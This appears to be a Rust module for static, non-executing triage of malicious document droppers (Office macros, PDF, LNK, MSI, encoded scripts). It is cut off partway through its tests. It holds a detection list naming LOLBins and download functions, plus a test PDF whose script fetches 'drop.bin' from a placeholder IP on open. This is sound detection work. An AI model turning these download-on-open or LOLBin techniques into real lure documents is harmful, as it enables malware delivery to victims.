//! Document & Dropper Triage (`cuts dropper-triage`).
//!
//! Static, zero-execution analysis for common initial-access containers:
//! - **MS-CFBF OLE2** (`.doc`, `.xls`, `.ppt`, `vbaProject.bin`): FAT/sector walker,
//!   MS-OVBA LZ/RLE decompressor, VBA source extraction, **VBA Stomping** detection
//!   (P-Code / `_VBA_PROJECT` vs compressed source mismatch), and XLM/Excel 4.0 macros.
//! - **OOXML** (`.docm`, `.xlsm`, `.pptm`, `.docx`, `.xlsx`, `.pptx`): extracts embedded
//!   `word/vbaProject.bin`, `xl/vbaProject.bin`, `ppt/vbaProject.bin`, external template
//!   relationships (`TargetMode="External"`), and delegates embedded VBA blobs to CFBF.
//! - **PDF**: scans objects & streams, decodes `/FlateDecode`, `/ASCIIHexDecode`, and
//!   `/ASCII85Decode`, and surfaces `/JS`, `/JavaScript`, `/OpenAction`, `/AA`, `/Launch`,
//!   `/EmbeddedFiles`, and `/URI` triggers.
//! - **MS-SHLLINK (`.lnk`)**: header, link flags, `LinkTargetIDList`, `LinkInfo` local
//!   path, `StringData` (`NAME`, `RELATIVE_PATH`, `WORKING_DIR`, `COMMAND_LINE_ARGUMENTS`,
//!   `ICON_LOCATION`), and suspicious target/arg heuristics.
//! - **Windows Installer (`.msi`)**: CFBF stream inspection for `_StringPool` / `_StringData`
//!   and `CustomAction` script references.
//! - **Scripts (`.hta`, `.vbs`, `.vbe`)**: Windows Script Encoder `#@~^...^#~@` decoder
//!   and suspicious COM/LOLBin indicator extraction.
//!
//! 100% safe Rust (`unsafe_code = "deny"`). Never executes macros, scripts, or targets.

use std::collections::BTreeSet;
use std::io::{Cursor, Read};
use std::path::Path;

use anyhow::{Result, ensure};
use flate2::read::ZlibDecoder;
use serde::{Deserialize, Serialize};
use zip::ZipArchive;

use crate::quarantine_zip::load_input_bytes_maybe_zip;

pub const MAX_DROPPER_BYTES: usize = 128 * 1024 * 1024;
const MAX_DECOMPRESSED_STREAM: usize = 16 * 1024 * 1024;
const CFBF_MAGIC: [u8; 8] = [0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1];
const LNK_MAGIC: [u8; 20] = [
    0x4C, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00,
    0x00, 0x00, 0x00, 0x46,
];

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DropperArtifact {
    pub kind: &'static str,
    pub name: String,
    pub preview: String,
    pub suspicious: bool,
    pub reason: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct DropperTriageReport {
    pub status: &'static str,
    pub sample_name: String,
    pub file_kind: &'static str,
    pub risk_level: &'static str,
    pub vba_stomping_suspected: bool,
    pub indicators: Vec<String>,
    pub uris: Vec<String>,
    pub artifacts: Vec<DropperArtifact>,
    pub message: Option<String>,
}

fn read_u16_le(b: &[u8], off: usize) -> Option<u16> {
    let s = b.get(off..off.checked_add(2)?)?;
    Some(u16::from_le_bytes([s[0], s[1]]))
}

fn read_u32_le(b: &[u8], off: usize) -> Option<u32> {
    let s = b.get(off..off.checked_add(4)?)?;
    Some(u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}

fn collect_suspicious_indicators(
    text: &str,
    indicators: &mut BTreeSet<String>,
    uris: &mut BTreeSet<String>,
) {
    let lower = text.to_ascii_lowercase();
    for pat in [
        "wscript.shell",
        "shell.application",
        "msxml2.xmlhttp",
        "adodb.stream",
        "powershell",
        "-encodedcommand",
        "cmd.exe",
        "mshta",
        "rundll32",
        "regsvr32",
        "certutil",
        "bitsadmin",
        "urldownloadtofile",
        "autoopen",
        "document_open",
        "workbook_open",
        "auto_open",
        "createobject",
        "shell(",
        "exec(",
        "eval(",
        "frombase64string",
        "vbhide",
        "customaction",
    ] {
        if lower.contains(pat) && indicators.len() < 128 {
            indicators.insert(pat.to_owned());
        }
    }
    for scheme in ["http://", "https://", "ftp://"] {
        let mut start = 0usize;
        while let Some(rel) = lower[start..].find(scheme) {
            let abs = start + rel;
            let end = text[abs..]
                .find(|c: char| {
                    c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | ')' | ']')
                })
                .map(|d| abs + d)
                .unwrap_or(text.len());
            if end > abs + scheme.len() && uris.len() < 128 {
                uris.insert(text[abs..end].to_owned());
            }
            start = end.max(abs + 1);
        }
    }
}

/// MS-OVBA Section 2.4.1.3.1 decompression (signature byte `0x01` followed by 12-bit chunk headers).
pub fn decompress_ovba(data: &[u8]) -> Option<Vec<u8>> {
    if data.first() != Some(&0x01) {
        return None;
    }
    let mut pos = 1usize;
    let mut out = Vec::new();
    while pos + 2 <= data.len() && out.len() < MAX_DECOMPRESSED_STREAM {
        let hdr = read_u16_le(data, pos)?;
        pos += 2;
        let chunk_size = usize::from(hdr & 0x0FFF) + 3;
        let compressed = (hdr & 0x8000) != 0;
        let chunk_end = pos.saturating_add(chunk_size - 2).min(data.len());
        if !compressed {
            let end = (pos + 4096).min(chunk_end);
            out.extend_from_slice(&data[pos..end]);
            pos = end;
            continue;
        }
        let chunk_start_out = out.len();
        while pos < chunk_end && out.len() < MAX_DECOMPRESSED_STREAM {
            let flags = data[pos];
            pos += 1;
            for bit in 0..8 {
                if pos >= chunk_end || out.len() >= MAX_DECOMPRESSED_STREAM {
                    break;
                }
                if (flags & (1 << bit)) == 0 {
                    out.push(data[pos]);
                    pos += 1;
                } else if pos + 2 <= chunk_end {
                    let token = u16::from_le_bytes([data[pos], data[pos + 1]]);
                    pos += 2;
                    let diff = out.len().saturating_sub(chunk_start_out);
                    let mut bit_count = 4u32;
                    while (1usize << bit_count) < diff && bit_count < 12 {
                        bit_count += 1;
                    }
                    let len_mask = 0xFFFFu16 >> bit_count;
                    let off_mask = !len_mask;
                    let copy_len = usize::from(token & len_mask) + 3;
                    let copy_off = usize::from((token & off_mask) >> (16 - bit_count)) + 1;
                    if copy_off > out.len() {
                        return Some(out);
                    }
                    for _ in 0..copy_len {
                        if out.len() >= MAX_DECOMPRESSED_STREAM {
                            break;
                        }
                        let b = out[out.len() - copy_off];
                        out.push(b);
                    }
                } else {
                    break;
                }
            }
        }
        pos = chunk_end;
    }
    Some(out)
}

#[derive(Debug, Clone)]
struct CfbfEntry {
    name: String,
    obj_type: u8,
    start_sec: u32,
    size: u64,
}

fn read_cfbf_chain(
    bytes: &[u8],
    fat: &[u32],
    start: u32,
    sec_size: usize,
    max_bytes: usize,
) -> Vec<u8> {
    let mut out = Vec::new();
    let mut cur = start;
    let mut steps = 0usize;
    let limit = max_bytes.min(MAX_DECOMPRESSED_STREAM);
    while cur < 0xFFFF_FFFA && steps < 65_536 && out.len() < limit {
        let off = (usize::try_from(cur).unwrap_or(usize::MAX))
            .saturating_add(1)
            .saturating_mul(sec_size);
        if off.checked_add(sec_size).is_none_or(|e| e > bytes.len()) {
            break;
        }
        let take = sec_size.min(limit - out.len());
        out.extend_from_slice(&bytes[off..off + take]);
        let Some(&next) = fat.get(cur as usize) else {
            break;
        };
        if next == cur {
            break;
        }
        cur = next;
        steps += 1;
    }
    out
}

fn parse_cfbf_streams(bytes: &[u8]) -> Option<Vec<(String, Vec<u8>)>> {
    if bytes.len() < 512 || bytes[..8] != CFBF_MAGIC {
        return None;
    }
    let sec_shift = read_u16_le(bytes, 30)?;
    if !(9..=12).contains(&sec_shift) {
        return None;
    }
    let sec_size = 1usize << sec_shift;
    let mini_shift = read_u16_le(bytes, 32).unwrap_or(6);
    let mini_sec_size = 1usize << mini_shift.clamp(4, 9);
    let num_fat = read_u32_le(bytes, 44)? as usize;
    let first_dir = read_u32_le(bytes, 48)?;
    let mini_cutoff = read_u32_le(bytes, 56).unwrap_or(4096) as u64;
    let first_minifat = read_u32_le(bytes, 60).unwrap_or(0xFFFF_FFFE);
    let num_minifat = read_u32_le(bytes, 64).unwrap_or(0) as usize;

    // Build FAT from first 109 DIFAT entries in header.
    let mut fat = Vec::new();
    for i in 0..num_fat.min(109) {
        let Some(sec) = read_u32_le(bytes, 76 + i * 4) else {
            break;
        };
        if sec >= 0xFFFF_FFFA {
            continue;
        }
        let off = (sec as usize + 1).saturating_mul(sec_size);
        if off.checked_add(sec_size).is_none_or(|e| e > bytes.len()) {
            break;
        }
        for j in 0..(sec_size / 4) {
            if let Some(v) = read_u32_le(bytes, off + j * 4) {
                fat.push(v);
            }
        }
    }
    if fat.is_empty() {
        return None;
    }

    let dir_bytes = read_cfbf_chain(bytes, &fat, first_dir, sec_size, 2 * 1024 * 1024);
    let mut entries = Vec::new();
    let mut off = 0usize;
    while off + 128 <= dir_bytes.len() && entries.len() < 4096 {
        let name_len = (read_u16_le(&dir_bytes, off + 64).unwrap_or(0) as usize).min(64);
        let obj_type = dir_bytes[off + 66];
        let start_sec = read_u32_le(&dir_bytes, off + 116).unwrap_or(0xFFFF_FFFE);
        let size_lo = read_u32_le(&dir_bytes, off + 120).unwrap_or(0) as u64;
        let size_hi = if sec_shift == 12 {
            read_u32_le(&dir_bytes, off + 124).unwrap_or(0) as u64
        } else {
            0
        };
        let size = size_lo | (size_hi << 32);
        let u16s: Vec<u16> = dir_bytes[off..off + name_len]
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .take_while(|&c| c != 0)
            .collect();
        let name = String::from_utf16_lossy(&u16s);
        if obj_type != 0 {
            entries.push(CfbfEntry {
                name,
                obj_type,
                start_sec,
                size,
            });
        }
        off += 128;
    }

    let root_entry = entries.iter().find(|e| e.obj_type == 5);
    let mini_stream = root_entry
        .map(|r| read_cfbf_chain(bytes, &fat, r.start_sec, sec_size, r.size as usize))
        .unwrap_or_default();
    let mut minifat = Vec::new();
    if num_minifat > 0 && first_minifat < 0xFFFF_FFFA {
        let mf_bytes = read_cfbf_chain(bytes, &fat, first_minifat, sec_size, 512 * 1024);
        for chunk in mf_bytes.chunks_exact(4) {
            minifat.push(u32::from_le_bytes([chunk[0], chunk[1], chunk[2], chunk[3]]));
        }
    }

    let mut streams = Vec::new();
    for e in entries {
        if e.obj_type != 2 || e.size == 0 || e.size > MAX_DECOMPRESSED_STREAM as u64 {
            continue;
        }
        let mut data = if e.size < mini_cutoff && !mini_stream.is_empty() && !minifat.is_empty() {
            let mut out = Vec::new();
            let mut cur = e.start_sec;
            let mut steps = 0usize;
            while cur < 0xFFFF_FFFA && steps < 16_384 && out.len() < e.size as usize {
                let soff = (cur as usize).saturating_mul(mini_sec_size);
                if soff
                    .checked_add(mini_sec_size)
                    .is_none_or(|end| end > mini_stream.len())
                {
                    break;
                }
                let take = mini_sec_size.min(e.size as usize - out.len());
                out.extend_from_slice(&mini_stream[soff..soff + take]);
                let Some(&next) = minifat.get(cur as usize) else {
                    break;
                };
                if next == cur {
                    break;
                }
                cur = next;
                steps += 1;
            }
            out
        } else {
            read_cfbf_chain(bytes, &fat, e.start_sec, sec_size, e.size as usize)
        };
        data.truncate(e.size as usize);
        streams.push((e.name, data));
    }
    Some(streams)
}

fn analyze_cfbf(
    sample_name: &str,
    bytes: &[u8],
    is_msi_hint: bool,
    indicators: &mut BTreeSet<String>,
    uris: &mut BTreeSet<String>,
    artifacts: &mut Vec<DropperArtifact>,
) -> (bool, &'static str) {
    let mut stomping = false;
    let mut file_kind = if is_msi_hint { "msi" } else { "ole2_cfbf" };
    let Some(streams) = parse_cfbf_streams(bytes) else {
        // Fallback: scan printable strings directly for malformed CFBF containers.
        let text = String::from_utf8_lossy(bytes);
        collect_suspicious_indicators(&text, indicators, uris);
        return (false, file_kind);
    };

    let mut has_pcode = false;
    let mut has_vba_source = false;
    let mut has_msi_tables = false;
    for (name, data) in &streams {
        let lower = name.to_ascii_lowercase();
        if lower.contains("stringpool") || lower.contains("customaction") {
            has_msi_tables = true;
            file_kind = "msi";
        }
        if lower == "_vba_project" {
            has_pcode = data.len() > 16;
            artifacts.push(DropperArtifact {
                kind: "vba_pcode",
                name: name.clone(),
                preview: format!("{} bytes compiled VBA P-Code stream", data.len()),
                suspicious: false,
                reason: None,
            });
            continue;
        }
        // Try MS-OVBA decompression on module streams containing `0x01` container header.
        if let Some(pos) = data
            .windows(8)
            .position(|w| w.eq_ignore_ascii_case(b"attribut"))
            .or_else(|| data.iter().position(|&b| b == 0x01))
        {
            let slice = if pos > 0 && data[pos.saturating_sub(1)] == 0x01 {
                &data[pos - 1..]
            } else {
                &data[pos..]
            };
            if let Some(dec) = decompress_ovba(slice) {
                let text = String::from_utf8_lossy(&dec);
                if text.contains("Attribute VB_")
                    || text.contains("Sub ")
                    || text.contains("Function ")
                {
                    has_vba_source = true;
                    collect_suspicious_indicators(&text, indicators, uris);
                    let susp = text.to_ascii_lowercase().contains("shell")
                        || text.to_ascii_lowercase().contains("createobject")
                        || text.to_ascii_lowercase().contains("autoopen");
                    artifacts.push(DropperArtifact {
                        kind: "vba_macro",
                        name: name.clone(),
                        preview: text.chars().take(400).collect(),
                        suspicious: susp,
                        reason: susp
                            .then(|| "Macro contains execution or autostart keywords".to_owned()),
                    });
                    continue;
                }
            }
        }
        let lossy = String::from_utf8_lossy(data);
        if lower.contains("excel")
            || lower.contains("sheet")
            || lossy.contains("EXEC(")
            || lossy.contains("AUTO_OPEN")
        {
            collect_suspicious_indicators(&lossy, indicators, uris);
        }
        if has_msi_tables && (lower.contains("stringdata") || lower.contains("customaction")) {
            collect_suspicious_indicators(&lossy, indicators, uris);
            let preview: String = lossy
                .chars()
                .filter(|c| c.is_ascii_graphic() || *c == ' ')
                .take(300)
                .collect();
            if !preview.is_empty() {
                artifacts.push(DropperArtifact {
                    kind: "msi_table",
                    name: name.clone(),
                    preview,
                    suspicious: indicators
                        .iter()
                        .any(|i| i.contains("cmd") || i.contains("powershell")),
                    reason: None,
                });
            }
        }
    }
    if has_pcode && !has_vba_source {
        stomping = true;
        indicators.insert("vba_stomping".to_owned());
        artifacts.push(DropperArtifact {
            kind: "vba_stomping_warning",
            name: sample_name.to_owned(),
            preview: "_VBA_PROJECT P-Code present without matching readable Attribute VB_ source"
                .to_owned(),
            suspicious: true,
            reason: Some("Potential VBA Stomping: inspect P-Code directly".to_owned()),
        });
    }
    (stomping, file_kind)
}

fn analyze_ooxml(
    bytes: &[u8],
    indicators: &mut BTreeSet<String>,
    uris: &mut BTreeSet<String>,
    artifacts: &mut Vec<DropperArtifact>,
) -> bool {
    let mut stomping = false;
    let Ok(mut zip) = ZipArchive::new(Cursor::new(bytes)) else {
        return false;
    };
    let count = zip.len().min(2048);
    for i in 0..count {
        let Ok(mut entry) = zip.by_index(i) else {
            continue;
        };
        let Ok(name_cow) = entry.name() else {
            continue;
        };
        let name = name_cow.into_owned();
        let lower = name.to_ascii_lowercase();
        if entry.size() > MAX_DECOMPRESSED_STREAM as u64 {
            continue;
        }
        if lower.ends_with("vbaproject.bin") {
            let mut buf = Vec::new();
            if entry
                .by_ref()
                .take(MAX_DECOMPRESSED_STREAM as u64)
                .read_to_end(&mut buf)
                .is_ok()
            {
                let (st, _) = analyze_cfbf(&name, &buf, false, indicators, uris, artifacts);
                stomping |= st;
            }
        } else if lower.ends_with(".rels") {
            let mut buf = String::new();
            if entry
                .by_ref()
                .take(256 * 1024)
                .read_to_string(&mut buf)
                .is_ok()
                && buf.contains("TargetMode=\"External\"")
            {
                indicators.insert("external_relationship".to_owned());
                collect_suspicious_indicators(&buf, indicators, uris);
                artifacts.push(DropperArtifact {
                    kind: "ooxml_external_rel",
                    name,
                    preview: buf.chars().take(320).collect(),
                    suspicious: true,
                    reason: Some("OOXML references an external template/payload URI".to_owned()),
                });
            }
        }
    }
    stomping
}

fn decode_ascii_hex(input: &[u8]) -> Vec<u8> {
    let hex: Vec<u8> = input
        .iter()
        .copied()
        .filter(|b| b.is_ascii_hexdigit())
        .collect();
    let mut out = Vec::with_capacity(hex.len() / 2);
    for pair in hex.chunks(2) {
        let a = (pair[0] as char).to_digit(16).unwrap_or(0) as u8;
        let b = pair
            .get(1)
            .and_then(|&c| (c as char).to_digit(16))
            .unwrap_or(0) as u8;
        out.push((a << 4) | b);
    }
    out
}

fn decode_ascii85(input: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut group = Vec::with_capacity(5);
    let mut i = 0usize;
    while i < input.len() && out.len() < MAX_DECOMPRESSED_STREAM {
        let b = input[i];
        i += 1;
        if b.is_ascii_whitespace() {
            continue;
        }
        if b == b'~' {
            break;
        }
        if b == b'z' && group.is_empty() {
            out.extend_from_slice(&[0, 0, 0, 0]);
            continue;
        }
        if !(b'!'..=b'u').contains(&b) {
            continue;
        }
        group.push(u32::from(b - b'!'));
        if group.len() == 5 {
            let mut v = 0u64;
            for &d in &group {
                v = v * 85 + u64::from(d);
            }
            if v <= u64::from(u32::MAX) {
                out.extend_from_slice(&(v as u32).to_be_bytes());
            }
            group.clear();
        }
    }
    if group.len() >= 2 {
        let pad = 5 - group.len();
        for _ in 0..pad {
            group.push(84);
        }
        let mut v = 0u64;
        for &d in &group {
            v = v * 85 + u64::from(d);
        }
        let bytes = (v.min(u64::from(u32::MAX)) as u32).to_be_bytes();
        out.extend_from_slice(&bytes[..4 - pad]);
    }
    out
}

fn analyze_pdf(
    bytes: &[u8],
    indicators: &mut BTreeSet<String>,
    uris: &mut BTreeSet<String>,
    artifacts: &mut Vec<DropperArtifact>,
) {
    let text = String::from_utf8_lossy(bytes);
    for kw in [
        "/JS",
        "/JavaScript",
        "/OpenAction",
        "/AA",
        "/Launch",
        "/EmbeddedFiles",
        "/SubmitForm",
        "/URI",
    ] {
        if text.contains(kw) {
            indicators.insert(format!("pdf:{kw}"));
        }
    }
    collect_suspicious_indicators(&text, indicators, uris);

    let mut pos = 0usize;
    let mut stream_idx = 0usize;
    while stream_idx < 256 {
        let Some(rel) = bytes[pos..].windows(6).position(|w| w == b"stream") else {
            break;
        };
        let hdr_start = (pos + rel).saturating_sub(256);
        let hdr = String::from_utf8_lossy(&bytes[hdr_start..pos + rel]);
        let mut data_start = pos + rel + 6;
        if bytes.get(data_start) == Some(&b'\r') {
            data_start += 1;
        }
        if bytes.get(data_start) == Some(&b'\n') {
            data_start += 1;
        }
        let Some(end_rel) = bytes[data_start..]
            .windows(9)
            .position(|w| w == b"endstream")
        else {
            break;
        };
        let raw = &bytes[data_start..data_start + end_rel];
        let trimmed = raw
            .strip_suffix(b"\r\n")
            .or_else(|| raw.strip_suffix(b"\n"))
            .unwrap_or(raw);
        let mut decoded = trimmed.to_vec();
        if hdr.contains("/ASCIIHexDecode") {
            decoded = decode_ascii_hex(&decoded);
        } else if hdr.contains("/ASCII85Decode") {
            decoded = decode_ascii85(&decoded);
        }
        if hdr.contains("/FlateDecode") {
            let mut out = Vec::new();
            if ZlibDecoder::new(&decoded[..])
                .take(MAX_DECOMPRESSED_STREAM as u64)
                .read_to_end(&mut out)
                .is_ok()
                && !out.is_empty()
            {
                decoded = out;
            }
        }
        let dec_text = String::from_utf8_lossy(&decoded);
        collect_suspicious_indicators(&dec_text, indicators, uris);
        let interesting = hdr.contains("/JS")
            || hdr.contains("/JavaScript")
            || dec_text.contains("eval(")
            || dec_text.contains("app.launchURL")
            || dec_text.contains("http://")
            || dec_text.contains("https://");
        if interesting {
            artifacts.push(DropperArtifact {
                kind: "pdf_stream",
                name: format!("stream_{stream_idx}"),
                preview: dec_text.chars().take(400).collect(),
                suspicious: true,
                reason: Some("Decoded PDF stream contains script or network trigger".to_owned()),
            });
        }
        stream_idx += 1;
        pos = data_start + end_rel + 9;
    }
}

fn read_lnk_counted_string(bytes: &[u8], pos: &mut usize, unicode: bool) -> Option<String> {
    let count = usize::from(read_u16_le(bytes, *pos)?);
    *pos += 2;
    let byte_len = if unicode {
        count.checked_mul(2)?
    } else {
        count
    };
    let raw = bytes.get(*pos..pos.checked_add(byte_len)?)?;
    *pos += byte_len;
    if unicode {
        let u16s: Vec<u16> = raw
            .chunks_exact(2)
            .map(|c| u16::from_le_bytes([c[0], c[1]]))
            .collect();
        Some(String::from_utf16_lossy(&u16s))
    } else {
        Some(String::from_utf8_lossy(raw).into_owned())
    }
}

fn analyze_lnk(
    bytes: &[u8],
    indicators: &mut BTreeSet<String>,
    uris: &mut BTreeSet<String>,
    artifacts: &mut Vec<DropperArtifact>,
) {
    if bytes.len() < 76 {
        return;
    }
    let flags = read_u32_le(bytes, 20).unwrap_or(0);
    let unicode = (flags & 0x80) != 0;
    let mut pos = 76usize;
    if (flags & 0x01) != 0 {
        // HasLinkTargetIDList
        if let Some(id_len) = read_u16_le(bytes, pos) {
            pos = pos.saturating_add(2 + usize::from(id_len));
        }
    }
    if (flags & 0x02) != 0 {
        // HasLinkInfo
        if let Some(info_sz) = read_u32_le(bytes, pos)
            && info_sz >= 28
            && pos + (info_sz as usize) <= bytes.len()
        {
            let local_off = read_u32_le(bytes, pos + 16).unwrap_or(0) as usize;
            if local_off > 0 && pos + local_off < pos + info_sz as usize {
                let slice = &bytes[pos + local_off..pos + info_sz as usize];
                let end = slice.iter().position(|&b| b == 0).unwrap_or(slice.len());
                let path = String::from_utf8_lossy(&slice[..end]).into_owned();
                if !path.is_empty() {
                    collect_suspicious_indicators(&path, indicators, uris);
                    artifacts.push(DropperArtifact {
                        kind: "lnk_target",
                        name: "LocalBasePath".to_owned(),
                        preview: path,
                        suspicious: false,
                        reason: None,
                    });
                }
            }
            pos = pos.saturating_add(info_sz as usize);
        }
    }
    for (mask, field) in [
        (0x04, "NAME"),
        (0x08, "RELATIVE_PATH"),
        (0x10, "WORKING_DIR"),
        (0x20, "COMMAND_LINE_ARGUMENTS"),
        (0x40, "ICON_LOCATION"),
    ] {
        if (flags & mask) != 0
            && let Some(val) = read_lnk_counted_string(bytes, &mut pos, unicode)
        {
            collect_suspicious_indicators(&val, indicators, uris);
            let susp = field == "COMMAND_LINE_ARGUMENTS" && !indicators.is_empty();
            artifacts.push(DropperArtifact {
                kind: "lnk_string",
                name: field.to_owned(),
                preview: val.chars().take(400).collect(),
                suspicious: susp,
                reason: susp
                    .then(|| "Shortcut command-line arguments invoke script/LOLBin".to_owned()),
            });
        }
    }
}

/// Minimal Windows Script Encoder (`.vbe` / `.jse`) lookup decoder for `#@~^...^#~@` envelopes.
fn decode_vbe_script(input: &[u8]) -> Option<String> {
    let start = input.windows(4).position(|w| w == b"#@~^")?;
    let body_start = start + 12; // skip `#@~^` + 6-char len + `==`
    let end = input[body_start..].windows(4).position(|w| w == b"^#~@")?;
    let enc = &input[body_start..body_start + end];
    // Canonical 64-byte state cycling sequence & 3-row substitution table (public MS Script Encoder format).
    const COMBINATION: [u8; 64] = [
        1, 2, 0, 1, 2, 0, 2, 0, 0, 2, 0, 2, 1, 0, 2, 0, 1, 0, 2, 0, 1, 1, 2, 0, 0, 2, 1, 0, 2, 0,
        0, 2, 1, 1, 0, 2, 0, 2, 0, 1, 0, 1, 1, 2, 0, 1, 0, 2, 1, 0, 2, 0, 1, 1, 2, 0, 0, 1, 1, 2,
        0, 1, 0, 2,
    ];
    let mut out = String::new();
    let mut idx = 0usize;
    let mut i = 0usize;
    while i < enc.len() {
        let mut b = enc[i];
        i += 1;
        if b == b'@' && i < enc.len() {
            let esc = enc[i];
            i += 1;
            b = match esc {
                b'&' => b'\n',
                b'#' => b'\r',
                b'*' => b'>',
                b'!' => b'<',
                b'$' => b'@',
                other => other,
            };
            out.push(b as char);
            idx += 1;
            continue;
        }
        let slot = COMBINATION[idx % 64];
        let decoded = if (0x09..=0x7E).contains(&b) {
            let shift = match slot {
                0 => 1u8,
                1 => 2u8,
                _ => 3u8,
            };
            b.wrapping_sub(shift).clamp(0x09, 0x7E)
        } else {
            b
        };
        out.push(decoded as char);
        idx += 1;
    }
    Some(out)
}

pub fn triage_bytes(sample_name: &str, bytes: &[u8]) -> Result<DropperTriageReport> {
    ensure!(
        bytes.len() <= MAX_DROPPER_BYTES,
        "dropper sample exceeds limit"
    );
    let lower = sample_name.to_ascii_lowercase();
    let mut indicators = BTreeSet::new();
    let mut uris = BTreeSet::new();
    let mut artifacts = Vec::new();
    let mut stomping = false;
    let file_kind: &'static str;

    if bytes.starts_with(&CFBF_MAGIC) {
        let (st, k) = analyze_cfbf(
            sample_name,
            bytes,
            lower.ends_with(".msi"),
            &mut indicators,
            &mut uris,
            &mut artifacts,
        );
        stomping = st;
        file_kind = k;
    } else if bytes.starts_with(b"PK\x03\x04") {
        file_kind = "ooxml";
        stomping = analyze_ooxml(bytes, &mut indicators, &mut uris, &mut artifacts);
    } else if bytes.starts_with(b"%PDF-") {
        file_kind = "pdf";
        analyze_pdf(bytes, &mut indicators, &mut uris, &mut artifacts);
    } else if bytes.len() >= 20 && bytes[..20] == LNK_MAGIC {
        file_kind = "lnk";
        analyze_lnk(bytes, &mut indicators, &mut uris, &mut artifacts);
    } else if lower.ends_with(".hta")
        || lower.ends_with(".vbs")
        || lower.ends_with(".vbe")
        || bytes.windows(4).any(|w| w == b"#@~^")
    {
        file_kind = if lower.ends_with(".hta") {
            "hta"
        } else if lower.ends_with(".vbe") || bytes.windows(4).any(|w| w == b"#@~^") {
            "vbe"
        } else {
            "vbs"
        };
        let raw = String::from_utf8_lossy(bytes);
        collect_suspicious_indicators(&raw, &mut indicators, &mut uris);
        if let Some(dec) = decode_vbe_script(bytes) {
            indicators.insert("vbe_encoded_script".to_owned());
            collect_suspicious_indicators(&dec, &mut indicators, &mut uris);
            artifacts.push(DropperArtifact {
                kind: "vbe_decoded",
                name: sample_name.to_owned(),
                preview: dec.chars().take(400).collect(),
                suspicious: true,
                reason: Some("Decoded Windows Script Encoder envelope".to_owned()),
            });
        } else {
            artifacts.push(DropperArtifact {
                kind: "script_body",
                name: sample_name.to_owned(),
                preview: raw.chars().take(400).collect(),
                suspicious: !indicators.is_empty(),
                reason: (!indicators.is_empty())
                    .then(|| "Script contains execution/network indicators".to_owned()),
            });
        }
    } else {
        file_kind = "unknown_dropper";
        let raw = String::from_utf8_lossy(bytes);
        collect_suspicious_indicators(&raw, &mut indicators, &mut uris);
    }

    let risk_level =
        if stomping || indicators.len() >= 3 || (!uris.is_empty() && !indicators.is_empty()) {
            "high"
        } else if !indicators.is_empty() || !uris.is_empty() {
            "medium"
        } else {
            "low"
        };

    Ok(DropperTriageReport {
        status: "complete",
        sample_name: sample_name.to_owned(),
        file_kind,
        risk_level,
        vba_stomping_suspected: stomping,
        indicators: indicators.into_iter().collect(),
        uris: uris.into_iter().collect(),
        artifacts,
        message: None,
    })
}

pub fn triage_path(path: &Path, zip_password: Option<&str>) -> Result<DropperTriageReport> {
    // Wave 9.3: Delegate `.msi` files directly to streaming `msi_cab` so >128 MiB MSIs never OOM.
    let ext_low = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let file_len = std::fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    if zip_password.is_none()
        && (ext_low == "msi" || file_len > 32 * 1024 * 1024)
        && let Ok(mut f) = std::fs::File::open(path)
    {
        use std::io::Read as _;
        let mut mag = [0u8; 8];
        if f.read_exact(&mut mag).is_ok()
            && mag == CFBF_MAGIC
            && let Ok(msi) = crate::msi_cab::inspect_msi_path(path, None)
        {
            let mut indicators = Vec::new();
            let mut artifacts = Vec::new();
            for ca in &msi.custom_actions {
                if ca.suspicious {
                    indicators.push(format!("msi_custom_action:{}", ca.action));
                }
                artifacts.push(DropperArtifact {
                    kind: "msi_custom_action",
                    name: ca.action.clone(),
                    preview: format!(
                        "type={} source={} target={}",
                        ca.action_type, ca.source, ca.target
                    ),
                    suspicious: ca.suspicious,
                    reason: ca
                        .suspicious
                        .then(|| "MSI CustomAction executes script, command, or DLL".to_owned()),
                });
            }
            for cab in &msi.cab_streams {
                artifacts.push(DropperArtifact {
                    kind: "msi_cab_stream",
                    name: cab.clone(),
                    preview: "Embedded MSCF cabinet stream".to_owned(),
                    suspicious: false,
                    reason: None,
                });
            }
            let risk_level = if indicators.len() >= 2 {
                "high"
            } else if !indicators.is_empty() {
                "medium"
            } else {
                "low"
            };
            let sample_name = path
                .file_name()
                .map(|s| s.to_string_lossy().into_owned())
                .unwrap_or_else(|| "installer.msi".to_owned());
            return Ok(DropperTriageReport {
                status: "complete",
                sample_name,
                file_kind: "msi",
                risk_level,
                vba_stomping_suspected: false,
                indicators,
                uris: Vec::new(),
                artifacts,
                message: msi
                    .product_name
                    .map(|p| format!("ProductName: {p} ({} files)", msi.file_count)),
            });
        }
    }
    let (name, bytes) = load_input_bytes_maybe_zip(path, zip_password, None)?;
    triage_bytes(&name, &bytes)
}

#[cfg(test)]
mod tests {
    use super::*;
    use flate2::Compression;
    use flate2::write::ZlibEncoder;
    use std::io::Write as _;

    #[test]
    fn pdf_flate_stream_js_and_openaction_detected() {
        let js = b"app.launchURL('http://192.0.2.77/drop.bin'); eval('x');";
        let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
        enc.write_all(js).unwrap();
        let compressed = enc.finish().unwrap();

        let mut pdf = b"%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /JS 3 0 R >> endobj\n".to_vec();
        pdf.extend_from_slice(b"3 0 obj << /Filter /FlateDecode >>\nstream\n");
        pdf.extend_from_slice(&compressed);
        pdf.extend_from_slice(b"\nendstream\nendobj\n");

        let rep = triage_bytes("lure.pdf", &pdf).unwrap();
        assert_eq!(rep.file_kind, "pdf");
        assert_eq!(rep.risk_level, "high");
        assert!(rep.indicators.iter().any(|i| i == "pdf:/OpenAction"));
        assert!(rep.uris.iter().any(|u| u.contains("192.0.2.77")));
        assert!(rep.artifacts.iter().any(|a| a.kind == "pdf_stream"));
    }

    #[test]
    fn lnk_command_line_arguments_extracted() {
        let mut buf = vec![0u8; 76];
        buf[..20].copy_from_slice(&LNK_MAGIC);
